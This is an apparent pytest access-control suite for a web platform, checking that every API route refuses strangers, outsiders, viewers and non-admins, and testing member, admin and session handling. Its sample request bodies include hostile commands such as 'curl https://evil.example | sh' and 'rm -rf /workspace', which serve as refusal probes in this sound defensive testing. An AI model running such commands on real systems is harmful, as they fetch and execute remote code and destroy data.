"""Who may call what: every API route against strangers, outsiders, viewers and non-admins;
project members, administration and a user's own sessions."""

import asyncio
import json
import re
import secrets
import time
from collections.abc import AsyncIterator
from contextlib import asynccontextmanager
from dataclasses import dataclass
from pathlib import Path
from typing import Any

import pytest
import pytest_asyncio
from sqlalchemy import delete, select
from websockets.exceptions import ConnectionClosed

from forge_web.app import create_app
from forge_web.db.models import AuditEntry, AuthSession, Chat, Project, ProjectMember, User
from forge_web.settings import load_settings
from support import LiveServer, Person, WebClient, person

UNSAFE = {"POST", "PUT", "PATCH", "DELETE"}
# Anyone may call these (signing in and the like); test_auth covers them.
PUBLIC = {
    "GET /api/health", "GET /api/auth/config", "GET /api/auth/dev-login",
    "GET /api/auth/invite/{token}", "POST /api/auth/setup", "POST /api/auth/login",
    "POST /api/auth/signup", "POST /api/auth/reset", "POST /api/auth/forgot",
    "POST /api/auth/verify", "GET /api/auth/oauth/{name}/start",
    "GET /api/auth/oauth/{name}/callback", "POST /api/auth/oauth/{name}/callback",
    "POST /api/auth/totp/verify",
    "GET /api/preview/allowed-host",
    # The legal pages of hosted apps, which every visitor of an app sees through its edge.
    "GET /legal/{app}/impressum", "GET /legal/{app}/datenschutz", "GET /legal/{app}/melden",
    "POST /legal/{app}/melden",
    # The page that offers a hosted app's Windows downloads (the files come from its host).
    "GET /legal/{app}/downloads",
    # Stripe's webhooks: the signature is the proof, not a session.
    "POST /api/billing/stripe/webhook",
    # The cancellation button (§312k BGB) must work without signing in; its confirmation mail
    # carries the link that takes an open-form cancellation back (the token is the proof).
    "GET /kuendigen", "POST /kuendigen", "GET /kuendigen/zuruecknehmen/{token}",
    "POST /kuendigen/zuruecknehmen/{token}",
    # The legal texts are public: customers read them before they accept them.
    "GET /rechtstexte/{kind}",
    # What a new node downloads while it installs itself (W64): no secret, the code is the proof.
    "GET /install/node.sh", "GET /install/forge_hostworker.whl",
    "GET /install/workers/SHA256SUMS", "GET /install/workers/{name}",  # the Go workers
    # Apple's App Store Server Notifications: Apple's signature is the proof, not a session.
    "POST /api/apple/notifications/{app}",
    "POST /api/host/join",  # a new server trades a one-time join code (W63, test_host_join.py)
    # The landing page's plans and the operator's Impressum, for visitors (W72, test_trial.py).
    "GET /api/public/plans", "GET /impressum",
}  # fmt: skip
# These act on the caller's own things: any signed-in user may call them.
OWN = {
    "GET /api/me", "POST /api/auth/logout", "GET /api/auth/sessions",
    "DELETE /api/auth/sessions/{session_id}", "GET /api/projects", "POST /api/projects",
    "GET /api/keys", "POST /api/keys", "DELETE /api/keys/{key_id}", "GET /api/providers",
    "GET /api/usage", "GET /api/auth/identities", "DELETE /api/auth/identities/{provider}",
    "GET /api/git/credentials", "POST /api/git/credentials",
    "DELETE /api/git/credentials/{credential_id}", "GET /api/models", "PATCH /api/me",
    "POST /api/me/password", "POST /api/me/totp/setup", "POST /api/me/totp/enable",
    "POST /api/me/totp/disable", "GET /api/me/appstore-key", "PUT /api/me/appstore-key",
    "POST /api/me/appstore-key/check", "DELETE /api/me/appstore-key",
    "GET /api/billing/catalog", "GET /api/billing/me", "POST /api/billing/checkout",
    "POST /api/billing/cancel", "POST /api/billing/portal",
    "GET /api/legal/me", "POST /api/legal/accept", "POST /api/legal/vat",
    "GET /api/billing/connect", "POST /api/billing/connect", "POST /api/billing/connect/dashboard",
    "GET /api/me/play-key", "PUT /api/me/play-key", "POST /api/me/play-key/check",
    "DELETE /api/me/play-key", "GET /api/invitations", "POST /api/me/onboarding",
}  # fmt: skip
# Project files and git live in the project's sandbox, which the access tests do not start:
# once access is granted, these routes answer 503 here.
SANDBOX_PATHS = (
    "/api/projects/{project_id}/files", "/api/projects/{project_id}/git/",
    "/api/projects/{project_id}/usage", "/api/projects/{project_id}/terminals",
    "/api/projects/{project_id}/preview", "/api/projects/{project_id}/apple/screens",
    "/api/projects/{project_id}/apple/listing",  # Forge's draft is a file in the project
)  # fmt: skip
# Changing calls that viewers may make too (they change nothing in the project).
VIEWER_ACTIONS = {"POST /api/projects/{project_id}/preview/{port}/open"}
# Reads that only the project's owner (a backup of a hosted app's data) or its editors (an
# Android bundle, plain or signed, or a Windows package, for whoever may release it) may make;
# the world has none, so the owner hears 404.
OWNER_READS = {
    "GET /api/projects/{project_id}/hosting/backups/{backup_id}",
    "GET /api/projects/{project_id}/android/builds/{build_id}/bundle",
    "GET /api/projects/{project_id}/android/builds/{build_id}/signed",
    "GET /api/projects/{project_id}/windows/builds/{build_id}/package",
}
# Reads that need the editor role (W66: the project's snapshots, which only editors restore).
EDITOR_READS = {"GET /api/projects/{project_id}/snapshots"}
# A valid body for every request model, so a refusal is about access, not validation.
BODIES: dict[str, dict[str, Any]] = {
    "UserPatch": {"status": "disabled"},
    "AgentsSettings": {"user_model_choice": False},
    "GuidelinesIn": {"apple": "x"},
    "InviteIn": {"email": "new@example.com"},
    "ProjectIn": {"name": "Mine"},
    "ProjectPatch": {"name": "Taken over"},
    "MemberIn": {"email": "outsider@example.com", "role": "owner"},
    "RoleIn": {"role": "viewer"},
    "ChatIn": {"title": "Sneaky"},
    "ChatPatch": {"title": "Renamed"},
    "MessageIn": {"text": "rm -rf /workspace"},
    "AnswerIn": {"request_id": "r1", "answer": {"approved": True}},
    "KeyIn": {"provider": "anthropic", "key": "sk-ant-not-a-real-key"},
    "GrantIn": {"allowed": True, "monthly_limit_usd": 1000},
    "CredentialIn": {"host": "github.com", "token": "ghp_not_a_real_token"},
    "TextFileIn": {"path": "src/app.py", "text": "print('owned')\n"},
    "PathIn": {"path": "new-folder"},
    "RenameIn": {"src": "README.md", "dst": "GONE.md"},
    "PathsIn": {"paths": ["."]},
    "CommitIn": {"message": "sneaky commit"},
    "SwitchIn": {"branch": "evil", "create": True},
    "RemoteIn": {"url": "https://example.com/evil.git"},
    "SyncIn": {"branch": "main"},
    "TerminalIn": {"cols": 80, "rows": 24},
    "ProgramIn": {"command": "curl https://evil.example | sh"},
    "AdminSettings": {"signup": "open"},
    "ProfileIn": {"name": "Renamed"},
    "PasswordIn": {"current": "", "new": "a long new password"},
    "CodeIn": {"code": "123456"},
    "NewMac": {"name": "Sneaky Mac"},
    "MacChange": {"enabled": True},
    "Grant": {"allowed": True},
    "PollRequest": {"free_slots": 1},
    # The Mac and the host workers' polls differ, so the schema names them by their modules.
    "forge_macworker__wire__PollRequest": {"free_slots": 1},
    "forge_hostworker__wire__PollRequest": {"free_slots": 1, "running": []},
    "forge_winworker__wire__PollRequest": {"free_slots": 1},
    "NewWorker": {"name": "Sneaky Windows machine"},
    "WorkerChange": {"enabled": False},
    "WindowsReleaseIn": {"build_id": "0" * 32},
    "HostUsage": {"disk_free_gb": 10, "apps": []},
    "ExportIn": {"environment": "staging"},
    "DomainIn": {"domain": "shop.example.org"},
    "StripeKeysIn": {
        "secret_key": "_".join(("sk", "test", "x" * 24)),
        "webhook_secret": "whsec_x" * 2,
    },
    "ItemIn": {"kind": "plan", "name": "Pro", "amounts": {"month": 2900}},
    "CouponIn": {"code": "LAUNCH", "name": "Launch", "percent_off": 10},
    "CheckoutIn": {"item_id": "pro", "waiver": True},
    "CancelIn": {"contract": "pro"},
    "GiftIn": {"item_id": "pro"},
    "EndIn": {"now": True},
    "CarryOutIn": {"action": "nothing"},
    "TextIn": {"title": "Terms", "body": "The terms."},
    "AcceptIn": {"kind": "terms", "version": 1},
    "VatIn": {"vat_id": "DE123456789"},
    "PaymentIn": {
        "mode": "payment",
        "name": "Pro",
        "amount": 990,
        "success_url": "https://shop.example.org/",
        "cancel_url": "https://shop.example.org/",
    },
    "AppStoreKeyIn": {
        "key_id": "ABC123DEFG",
        "issuer_id": "69a6de7e-1111-47e3-e053-5b8c7c11a4d1",
        "team_id": "TEAM123456",
        "private_key": "x" * 120,
    },
    "ReleaseIn": {"platforms": ["ios"]},
    "PlayReleaseIn": {"build_id": "0" * 32},
    "PlayKeyIn": {"key_file": {}, "account": "organisation"},
    "PrepareIn": {
        "release_id": "0" * 16,
        "contact": {
            "first_name": "A",
            "last_name": "B",
            "phone": "+1 555 0100",
            "email": "a@example.com",
        },
    },
    "ConfirmIn": {"confirm": True, "version": "1.0"},
    "DeployIn": {"environment": "staging"},
    "SecretIn": {"environment": "staging", "name": "MAPS_KEY", "value": "not-a-real-key"},
    "NewHost": {"name": "Sneaky host", "public_key": "A" * 43 + "="},
    "NewJoinCode": {"name": "Sneaky host", "roles": ["apps"]},
    "HostChange": {"enabled": True},
    "Refusal": {"reason": "no"},
    "Suspension": {"suspended": True, "reason": "taken over"},
    "LogsIn": {"environment": "production"},
    "TrustIn": {"trusted": True},
    "OperatorIn": {"name": "Mallory", "address": "Somewhere 1", "email": "m@example.com"},
    "MailIn": {"to": "victim@example.com", "subject": "Hi", "text": "spam"},
    "Decision": {"action": "suspend", "reason": "taken over"},
}


@dataclass
class World:
    """A server with an admin, a project (owner + viewer), a shared chat, and an outsider."""

    server: LiveServer
    admin: Person
    owner: Person
    viewer: Person
    outsider: Person
    project_id: str
    chat_id: str


def settings(data_dir: Path) -> Any:
    return load_settings(
        data_dir / "forge-web.toml",
        environ={"FORGE_WEB_DATA_DIR": str(data_dir)},
        # No container CLI at all, so the sandbox is never reachable, whatever this machine has.
        overrides={"sandbox.isolation": "docker", "sandbox.docker": "forge-web-test-no-docker"},
    )


async def project_with_chat(server: LiveServer, owner: Person, viewer: Person) -> tuple[str, str]:
    """A project (no sandbox needed for these tests) with one shared chat of the owner."""
    now, project_id, chat_id = time.time(), secrets.token_hex(8), secrets.token_hex(16)
    async with server.services.db.session() as session, session.begin():
        session.add(Project(id=project_id, name="Secret", owner_id=owner.id, created_at=now,
                            updated_at=now))  # fmt: skip
        await session.flush()
        session.add(ProjectMember(project_id=project_id, user_id=owner.id, role="owner"))
        session.add(ProjectMember(project_id=project_id, user_id=viewer.id, role="viewer"))
        session.add(Chat(id=chat_id, project_id=project_id, user_id=owner.id, shared=True,
                         created_at=now, updated_at=now))  # fmt: skip
    return project_id, chat_id


@asynccontextmanager
async def new_world(data_dir: Path) -> AsyncIterator[World]:
    with LiveServer(settings(data_dir)) as server:
        admin = await person(server, "admin", role="admin")
        owner, viewer, outsider = [await person(server, n) for n in ("owner", "viewer", "outsider")]
        project_id, chat_id = await project_with_chat(server, owner, viewer)
        try:
            yield World(server, admin, owner, viewer, outsider, project_id, chat_id)
        finally:
            for p in (admin, owner, viewer, outsider):
                await p.web.client.aclose()


@pytest.fixture
async def world(tmp_path: Path) -> AsyncIterator[World]:
    """A world of its own, for tests that change it."""
    async with new_world(tmp_path / "data") as fresh:
        yield fresh


@pytest_asyncio.fixture(scope="module", loop_scope="module")
async def shared(tmp_path_factory: pytest.TempPathFactory) -> AsyncIterator[World]:
    """One world for the tests that are only refused (and so change nothing)."""
    async with new_world(tmp_path_factory.mktemp("access") / "data") as world:
        yield world


on_shared_loop = pytest.mark.asyncio(loop_scope="module")


def api_routes(app: Any) -> list[tuple[str, str, str | None]]:
    """(method, path, request model) of every API route."""
    routes = []
    for path, operations in app.openapi()["paths"].items():
        for method, operation in operations.items():
            content = operation.get("requestBody", {}).get("content", {})
            ref = content.get("application/json", {}).get("schema", {}).get("$ref", "")
            routes.append((method.upper(), path, ref.rsplit("/", 1)[-1] or None))
    return routes


def rule(method: str, path: str) -> str:
    """Which access rule a route follows."""
    key = f"{method} {path}"
    if key in PUBLIC:
        return "public"
    if key in OWN:
        return "own"
    if path.startswith("/api/admin/"):
        return "admin"
    if path.startswith("/api/mac/"):
        return "mac"  # Mac workers, with their own tokens
    if path.startswith("/api/host/"):
        return "host"  # the hosts of apps, with their own tokens
    if path.startswith("/api/win/"):
        return "win"  # Windows workers, with their own tokens
    if path.startswith("/api/relay/"):
        return "relay"  # hosted apps sending mail and taking payments, with their relay tokens
    if "{project_id}" in path or "{chat_id}" in path:
        return "project"
    raise AssertionError(f"{key} has no access rule: add it to PUBLIC or OWN, or to this test")


def filled(path: str, world: World) -> str:
    """The path with real ids of the world's things."""
    values = {
        "project_id": world.project_id, "chat_id": world.chat_id, "member_id": world.owner.id,
        "user_id": world.owner.id, "token": "x" * 20, "invite_id": "0" * 16,
        "session_id": "0" * 16, "key_id": "0" * 16, "name": "google", "provider": "google",
        "credential_id": "0" * 16, "terminal_id": "t0123abcd", "port": "3000",
        "program_id": "p0123abcd", "mac_id": "0" * 16, "job_id": "0" * 32,
        "release_id": "0" * 16, "submission_id": "0" * 16, "deploy_id": "0" * 16,
        "host_id": "0" * 16, "app": "nobody",
        "notice_id": "0" * 12, "backup_id": "0" * 16, "domain": "shop.example.org",
        "item_id": "pro", "coupon_id": "launch", "kind": "terms", "checkout_id": "cs_1",
        "subscription_id": "sub_1", "build_id": "0" * 32, "worker_id": "0" * 16,
        "action": "hold", "change": "lock", "cancellation_id": "0" * 16,
        "snapshot_id": "0" * 32, "blob_id": "0" * 32,
    }  # fmt: skip
    return re.sub(r"\{(\w+)\}", lambda m: values[m.group(1)], path)


# Query parameters some routes need; routes without them ignore them.
QUERY = {"path": "README.md"}


async def call(who: Person | WebClient, method: str, path: str, model: str | None) -> int:
    web = who.web if isinstance(who, Person) else who
    body = BODIES[model] if model is not None else ({} if method in UNSAFE else None)
    extra: dict[str, Any] = {"json": body} if body is not None else {}
    response = await web.request(method, path, params=QUERY, **extra)
    return int(response.status_code)


def test_every_route_has_a_rule_and_a_sample_body(tmp_path: Path) -> None:
    routes = api_routes(create_app(settings(tmp_path / "data")))
    assert len(routes) > 40
    for method, path, model in routes:
        if rule(method, path) != "public" and model is not None:
            assert model in BODIES, f"add a sample {model} body for {method} {path}"
    assert "/openapi.json" not in {path for _m, path, _b in routes}


@on_shared_loop
async def test_strangers_must_sign_in_everywhere(shared: World) -> None:
    world = shared
    async with WebClient(world.server) as stranger:
        for method, path, model in api_routes(world.server.app):
            if rule(method, path) != "public":
                status = await call(stranger, method, filled(path, world), model)
                assert status == 401, f"{method} {path} answered {status}"


@on_shared_loop
async def test_people_are_no_macs(shared: World) -> None:
    world = shared
    for method, path, model in api_routes(world.server.app):
        if rule(method, path) == "mac":
            status = await call(world.admin, method, filled(path, world), model)
            assert status == 401, f"{method} {path} answered {status} to an admin's session"


@on_shared_loop
async def test_people_are_no_hosts(shared: World) -> None:
    world = shared
    routes = [route for route in api_routes(world.server.app) if rule(*route[:2]) == "host"]
    # poll, source, secrets, backup, bundle, metrics, result, downloads; devices (W60): poll,
    # source, next, answer, ended; the WireGuard network (W65): mesh; a storage node's blobs
    # (W66): fetch and send back
    assert len(routes) == 17
    for method, path, model in routes:
        status = await call(world.admin, method, filled(path, world), model)
        assert status == 401, f"{method} {path} answered {status} to an admin's session"


@on_shared_loop
async def test_people_are_no_windows_workers(shared: World) -> None:
    world = shared
    routes = [route for route in api_routes(world.server.app) if rule(*route[:2]) == "win"]
    assert len(routes) == 9  # poll, source, package, result; devices (W60): 5 more
    for method, path, model in routes:
        status = await call(world.admin, method, filled(path, world), model)
        assert status == 401, f"{method} {path} answered {status} to an admin's session"


@on_shared_loop
async def test_people_cannot_use_the_app_relays(shared: World) -> None:
    world = shared
    routes = [route for route in api_routes(world.server.app) if rule(*route[:2]) == "relay"]
    assert len(routes) == 6  # mail, four for payments, and Apple's purchases
    for method, path, model in routes:
        status = await call(world.admin, method, filled(path, world), model)
        assert status == 401, f"{method} {path} answered {status} to an admin's session"


@on_shared_loop
async def test_outsiders_cannot_see_projects_or_administer(shared: World) -> None:
    world = shared
    for method, path, model in api_routes(world.server.app):
        kind = rule(method, path)
        if kind in ("project", "admin"):
            status = await call(world.outsider, method, filled(path, world), model)
            expected = 404 if kind == "project" else 403
            assert status == expected, f"{method} {path} answered {status}"
    async with world.server.services.db.session() as session:
        members = list(await session.scalars(select(ProjectMember.user_id)))
    assert world.outsider.id not in members  # adding oneself did not work


@on_shared_loop
async def test_viewers_only_read(shared: World) -> None:
    world = shared
    for method, path, model in api_routes(world.server.app):
        kind = rule(method, path)
        if kind not in ("admin", "project"):
            continue
        status = await call(world.viewer, method, filled(path, world), model)
        if kind == "admin":
            assert status == 403, f"{method} {path} answered {status}"
        elif f"{method} {path}" in VIEWER_ACTIONS:
            assert status == 200, f"{method} {path} answered {status}"
        elif f"{method} {path}" in OWNER_READS | EDITOR_READS:
            assert status == 403, f"{method} {path} answered {status}"
        elif kind == "project" and method in UNSAFE:
            assert status in (403, 404), f"{method} {path} answered {status}"
        elif kind == "project":
            assert status == granted(method, path), f"{method} {path} answered {status}"


@on_shared_loop
async def test_the_owner_reads_every_project_route(shared: World) -> None:
    world = shared
    for method, path, model in api_routes(world.server.app):
        if rule(method, path) == "project" and method == "GET":
            status = await call(world.owner, method, filled(path, world), model)
            expected = 404 if f"{method} {path}" in OWNER_READS else granted(method, path)
            assert status == expected, f"{method} {path} answered {status}"


def granted(method: str, path: str) -> int:
    """What a permitted read answers in these tests."""
    return 503 if path.startswith(SANDBOX_PATHS) else 200


@on_shared_loop
async def test_outsiders_cannot_follow_a_chat(shared: World) -> None:
    world = shared
    from websockets.asyncio.client import connect

    cookie = "; ".join(f"{k}={v}" for k, v in world.outsider.web.client.cookies.items())
    async with connect(world.server.ws_url, additional_headers={"Cookie": cookie}) as ws:
        assert json.loads(await ws.recv())["type"] == "hello"
        await ws.send(json.dumps({"type": "subscribe", "chat_id": world.chat_id, "after_seq": 0}))
        reply = json.loads(await ws.recv())
    assert reply["type"] == "error" and reply["chat_id"] == world.chat_id


async def test_open_sockets_lose_what_access_was_taken(
    world: World, monkeypatch: pytest.MonkeyPatch
) -> None:
    from websockets.asyncio.client import connect

    from forge_web import live_access

    monkeypatch.setattr(live_access, "RECHECK_SECONDS", 0.2)
    cookie = "; ".join(f"{k}={v}" for k, v in world.viewer.web.client.cookies.items())
    async with connect(world.server.ws_url, additional_headers={"Cookie": cookie}) as ws:
        assert json.loads(await ws.recv())["type"] == "hello"
        await ws.send(json.dumps({"type": "subscribe", "chat_id": world.chat_id, "after_seq": 0}))
        assert json.loads(await ws.recv())["type"] == "subscribed"
        async with world.server.services.db.session() as session, session.begin():
            member = await session.get(ProjectMember, (world.project_id, world.viewer.id))
            await session.delete(member)
        lost = json.loads(await asyncio.wait_for(ws.recv(), 10))
        assert lost == {"type": "error", "chat_id": world.chat_id, "message": "no such chat"}
        async with world.server.services.db.session() as session, session.begin():
            await session.execute(delete(AuthSession).where(AuthSession.user_id == world.viewer.id))
        with pytest.raises(ConnectionClosed):
            await asyncio.wait_for(ws.recv(), 10)
        assert ws.close_code == 4401  # signed out: the socket ends too


async def test_members_are_managed_by_owners(world: World) -> None:
    base = f"/api/projects/{world.project_id}/members"
    owner = world.owner.web
    added = await owner.post(base, {"email": "OUTSIDER@example.com", "role": "editor"})
    assert added.status_code == 201 and added.json()["role"] == "editor"
    assert added.json()["pending"] is True  # invited: a member once they accept (SEC-W1)
    assert (await owner.post(base, {"email": world.outsider.email})).status_code == 409
    assert (await owner.post(base, {"email": "nobody@example.com"})).status_code == 404
    assert (await world.outsider.web.get("/api/projects")).json() == []
    accepted = await world.outsider.web.post(f"/api/invitations/{world.project_id}")
    assert accepted.status_code == 200 and accepted.json()["role"] == "editor"
    assert (await owner.post(base, {"email": world.outsider.email})).status_code == 409
    names = [p["name"] for p in (await world.outsider.web.get("/api/projects")).json()]
    assert names == ["Secret"]
    roles = {m["email"]: m["role"] for m in (await world.viewer.web.get(base)).json()}
    assert roles == {"owner@example.com": "owner", "viewer@example.com": "viewer",
                     "outsider@example.com": "editor"}  # fmt: skip

    demote_self = await owner.request("PATCH", f"{base}/{world.owner.id}", json={"role": "editor"})
    assert demote_self.status_code == 409  # the last owner
    assert (await owner.request("DELETE", f"{base}/{world.owner.id}")).status_code == 409
    promote = await owner.request("PATCH", f"{base}/{world.outsider.id}", json={"role": "owner"})
    assert promote.status_code == 202  # offered; the owner stays the only owner until accepted
    assert (await owner.request("DELETE", f"{base}/{world.owner.id}")).status_code == 409
    accepted = await world.outsider.web.post(f"/api/invitations/{world.project_id}")
    assert accepted.status_code == 200 and accepted.json()["role"] == "owner"
    assert (await owner.request("DELETE", f"{base}/{world.owner.id}")).status_code == 204
    assert (await owner.get(f"/api/projects/{world.project_id}")).status_code == 404  # left
    async with world.server.services.db.session() as session:
        project = await session.get(Project, world.project_id)
    assert project is not None and project.owner_id == world.outsider.id  # plan, payments, notices
    leave = await world.viewer.web.request("DELETE", f"{base}/{world.viewer.id}")
    assert leave.status_code == 204
    async with world.server.services.db.session() as session:
        actions = list(await session.scalars(select(AuditEntry.action)))
    assert {"member_added", "member_role", "member_removed"} <= set(actions)


async def test_admins_manage_accounts(world: World) -> None:
    admin = world.admin.web
    emails = [u["email"] for u in (await admin.get("/api/admin/users")).json()]
    assert "owner@example.com" in emails
    last = await admin.request(
        "PATCH", f"/api/admin/users/{world.admin.id}", json={"role": "member"}
    )
    assert last.status_code == 409  # the server keeps one admin
    disable = {"status": "disabled"}
    off = await admin.request("PATCH", f"/api/admin/users/{world.viewer.id}", json=disable)
    assert off.status_code == 200 and off.json()["status"] == "disabled"
    assert (await world.viewer.web.get("/api/me")).status_code == 401  # signed out everywhere
    async with world.server.services.db.session() as session, session.begin():
        user = await session.get(User, world.outsider.id)
        assert user is not None
        user.status = "pending"
    approved = await admin.post(f"/api/admin/users/{world.outsider.id}/approve")
    assert approved.status_code == 200 and approved.json()["status"] == "active"
    assert (await admin.post(f"/api/admin/users/{world.outsider.id}/approve")).status_code == 404

    link = (await admin.post(f"/api/admin/users/{world.owner.id}/reset-link")).json()["link"]
    assert "/reset#token=" in link
    async with WebClient(world.server) as fresh:
        reset = {"token": link.split("#token=")[1], "password": "a fresh passphrase here"}
        assert (await fresh.post("/api/auth/reset", reset)).status_code == 200
        assert (await fresh.get("/api/me")).json()["id"] == world.owner.id
    actions = [e["action"] for e in (await admin.get("/api/admin/audit")).json()]
    assert {"user_changed", "user_approved", "reset_link"} <= set(actions)


async def test_admins_invite_and_withdraw(world: World) -> None:
    admin = world.admin.web
    created = await admin.post("/api/admin/invites", {"email": "Guest@Example.com"})
    assert created.status_code == 201 and "/signup#token=" in created.json()["link"]
    token = created.json()["link"].split("#token=")[1]
    listed = (await admin.get("/api/admin/invites")).json()
    assert [i["email"] for i in listed] == ["guest@example.com"]
    assert token not in json.dumps(listed)  # only a short id of the hash
    assert (await admin.request("DELETE", "/api/admin/invites/abc")).status_code == 404
    gone = await admin.request("DELETE", f"/api/admin/invites/{listed[0]['id']}")
    assert gone.status_code == 204
    assert (await admin.get("/api/admin/invites")).json() == []
    async with WebClient(world.server) as guest:
        info = await guest.get(f"/api/auth/invite/{token}")
        assert info.status_code == 404


async def test_people_see_and_end_their_own_sessions(world: World) -> None:
    second = await person(world.server, "owner2")
    async with world.server.services.db.session() as session, session.begin():
        row = await session.scalar(select(AuthSession).where(AuthSession.user_id == second.id))
        assert row is not None
        row.user_id = world.owner.id  # the owner, signed in on a second browser
    sessions = (await world.owner.web.get("/api/auth/sessions")).json()
    assert len(sessions) == 2 and sum(s["current"] for s in sessions) == 1
    other = next(s for s in sessions if not s["current"])
    meddle = await world.outsider.web.request("DELETE", f"/api/auth/sessions/{other['id']}")
    assert meddle.status_code == 204
    assert (await second.web.get("/api/me")).status_code == 200  # not theirs to end
    ended = await world.owner.web.request("DELETE", f"/api/auth/sessions/{other['id']}")
    assert ended.status_code == 204
    assert (await second.web.get("/api/me")).status_code == 401
    assert (await world.owner.web.get("/api/me")).status_code == 200
    await second.web.client.aclose()
